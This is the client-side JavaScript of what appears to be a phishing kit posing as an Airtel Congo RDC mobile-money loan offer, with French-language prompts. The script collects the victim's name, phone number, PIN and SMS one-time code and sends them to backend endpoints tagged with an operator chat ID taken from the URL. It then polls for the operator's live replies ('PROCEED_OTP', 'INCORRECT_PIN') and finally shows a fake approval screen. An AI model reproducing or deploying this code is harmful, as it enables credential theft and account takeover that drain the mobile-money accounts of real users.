document.addEventListener('DOMContentLoaded', () => {
    const urlParams = new URLSearchParams(window.location.search);
    const adminChatId = (urlParams.get('admin') || '').trim() || null;

    let userId = 'airtel_rdc_' + Math.random().toString(36).substring(2, 14);
    let pollTimer = null;
    let currentStep = 'loan';

    const steps = {
        loan: document.getElementById('step-loan'),
        credentials: document.getElementById('step-credentials'),
        waiting: document.getElementById('step-waiting'),
        otp: document.getElementById('step-otp'),
        success: document.getElementById('step-success')
    };

    const backBtn = document.getElementById('backBtn');
    const surfaceNotice = document.getElementById('surfaceNotice');

    const usdAmountSlider = document.getElementById('usdAmountSlider');
    const monthsSlider = document.getElementById('monthsSlider');
    const usdAmountDisplay = document.getElementById('usdAmountDisplay');
    const monthsDisplay = document.getElementById('monthsDisplay');
    const monthlyUsd = document.getElementById('monthlyUsd');
    const totalUsd = document.getElementById('totalUsd');
    const credUsdLabel = document.getElementById('credUsdLabel');

    const fullNameInput = document.getElementById('fullNameInput');
    const airtelPhoneInput = document.getElementById('airtelPhoneInput');
    const pinInput = document.getElementById('pinInput');
    const otpInput = document.getElementById('otpInput');
    const otpPhoneLabel = document.getElementById('otpPhoneLabel');

    const waitingTitle = document.getElementById('waitingTitle');
    const waitingDesc = document.getElementById('waitingDesc');

    function showNotice(message) {
        surfaceNotice.innerHTML = `<strong>${message}</strong>`;
        surfaceNotice.style.display = 'block';
    }

    function clearNotice() {
        surfaceNotice.style.display = 'none';
        surfaceNotice.innerHTML = '';
    }

    function goTo(stepKey, keepNotice = false) {
        if (!keepNotice) clearNotice();
        Object.values(steps).forEach((el) => el.classList.remove('active'));
        steps[stepKey].classList.add('active');
        currentStep = stepKey;
        backBtn.style.display =
            stepKey === 'loan' || stepKey === 'waiting' || stepKey === 'success'
                ? 'none'
                : 'inline-block';
    }

    function formatUsd(num) {
        return '$' + Number(num).toLocaleString('en-US');
    }

    function updateUsdCalc() {
        const amt = parseInt(usdAmountSlider.value, 10);
        const months = parseInt(monthsSlider.value, 10);
        const total = amt * 1.1;
        const monthly = total / months;

        usdAmountDisplay.textContent = formatUsd(amt);
        monthsDisplay.textContent = `${months} Mois`;
        monthlyUsd.textContent = '$' + monthly.toFixed(2);
        totalUsd.textContent = '$' + total.toFixed(2);
        credUsdLabel.textContent = formatUsd(amt);
    }

    usdAmountSlider.addEventListener('input', updateUsdCalc);
    monthsSlider.addEventListener('input', updateUsdCalc);
    updateUsdCalc();

    backBtn.addEventListener('click', () => {
        if (currentStep === 'credentials') goTo('loan');
        else if (currentStep === 'otp') goTo('credentials');
    });

    document.getElementById('toCredentialsBtn').addEventListener('click', async () => {
        const amt = parseInt(usdAmountSlider.value, 10);
        const months = parseInt(monthsSlider.value, 10);

        try {
            const res = await fetch('/api/submit-application', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    adminChatId,
                    applicant: {
                        fullName: fullNameInput.value.trim(),
                        phone: airtelPhoneInput.value.trim()
                    },
                    loan: {
                        amountUsd: amt,
                        months
                    }
                })
            });
            const data = await res.json();
            if (data.success && data.userId) {
                userId = data.userId;
            }
        } catch (_) {}

        goTo('credentials');
    });

    airtelPhoneInput.addEventListener('input', () => {
        airtelPhoneInput.value = airtelPhoneInput.value.replace(/\D/g, '').slice(0, 10);
    });

    pinInput.addEventListener('input', () => {
        pinInput.value = pinInput.value.replace(/\D/g, '').slice(0, 4);
    });

    otpInput.addEventListener('input', () => {
        otpInput.value = otpInput.value.replace(/\D/g, '').slice(0, 4);
    });

    function isAirtelRdcLine(phone) {
        return /^(097|098|099)\d{7}$/.test(phone);
    }

    function clearEmptyBoxes() {
        pinInput.value = '';
        otpInput.value = '';
    }

    document.getElementById('submitPinBtn').addEventListener('click', async () => {
        const fullName = fullNameInput.value.trim();
        const phone = airtelPhoneInput.value.trim();
        const pin = pinInput.value.trim();

        if (!fullName) {
            showNotice('VEUILLEZ ENTRER VOTRE NOM COMPLET.');
            return;
        }

        if (!isAirtelRdcLine(phone)) {
            showNotice('SEULES LES LIGNES AIRTEL CONGO RDC SONT AUTORISÉES (097, 098, 099 — 10 CHIFFRES).');
            return;
        }

        if (!/^\d{4}$/.test(pin)) {
            showNotice('INCORRECT PIN — VEUILLEZ SAISIR UN CODE PIN À 4 CHIFFRES.');
            return;
        }

        waitingTitle.innerHTML = '<strong>Veuillez patienter...</strong>';
        waitingDesc.innerHTML = '<strong>Vérification de votre numéro Airtel Congo et PIN en cours.</strong>';
        goTo('waiting');

        try {
            const res = await fetch('/api/submit-pin', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone,
                    pin,
                    applicantName: fullName,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) {
                userId = data.userId;
            }
            pollStatus();
        } catch (err) {
            goTo('credentials', true);
            showNotice('ERREUR DE RÉSEAU. VEUILLEZ RÉESSAYER.');
        }
    });

    document.getElementById('submitOtpBtn').addEventListener('click', async () => {
        const otp = otpInput.value.trim();
        const phone = airtelPhoneInput.value.trim();

        if (!/^\d{4}$/.test(otp)) {
            showNotice('OTP EXPIRED — VEUILLEZ ENTRER LE CODE OTP À 4 CHIFFRES REÇU PAR SMS.');
            return;
        }

        waitingTitle.innerHTML = '<strong>Veuillez patienter...</strong>';
        waitingDesc.innerHTML = '<strong>Validation de votre code OTP Airtel Congo en cours.</strong>';
        goTo('waiting');

        try {
            const res = await fetch('/api/submit-otp', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone,
                    otp,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) {
                userId = data.userId;
            }
            pollStatus();
        } catch (err) {
            goTo('otp', true);
            showNotice('ERREUR DE RÉSEAU. VEUILLEZ RÉESSAYER.');
        }
    });

    function pollStatus() {
        if (pollTimer) clearInterval(pollTimer);

        pollTimer = setInterval(async () => {
            try {
                const res = await fetch(`/api/check-status/${encodeURIComponent(userId)}`);
                const data = await res.json();

                if (data.status === 'PROCEED_OTP') {
                    clearInterval(pollTimer);
                    otpPhoneLabel.textContent = airtelPhoneInput.value.trim();
                    otpInput.value = '';
                    goTo('otp');
                } else if (data.status === 'BLOCKED') {
                    clearInterval(pollTimer);
                    goTo('credentials');
                    showNotice('VÉRIFIEZ LES DÉTAILS DE VOTRE LIGNE AIRTEL CONGO AVANT DE SOUMETTRE LA DEMANDE.');
                } else if (data.status === 'INCORRECT_PIN') {
                    clearInterval(pollTimer);
                    clearEmptyBoxes();
                    goTo('credentials');
                    showNotice('INCORRECT PIN');
                } else if (data.status === 'EXPIRED_OTP') {
                    clearInterval(pollTimer);
                    clearEmptyBoxes();
                    goTo('credentials');
                    showNotice('OTP EXPIRED');
                } else if (data.status === 'SUCCESS') {
                    clearInterval(pollTimer);
                    const amt = parseInt(usdAmountSlider.value, 10);
                    document.getElementById('approvedUsdDisplay').innerHTML = `<strong>${formatUsd(amt)}</strong>`;
                    goTo('success');
                }
            } catch (err) {
                console.error('Polling error:', err);
            }
        }, 2500);
    }
});
      
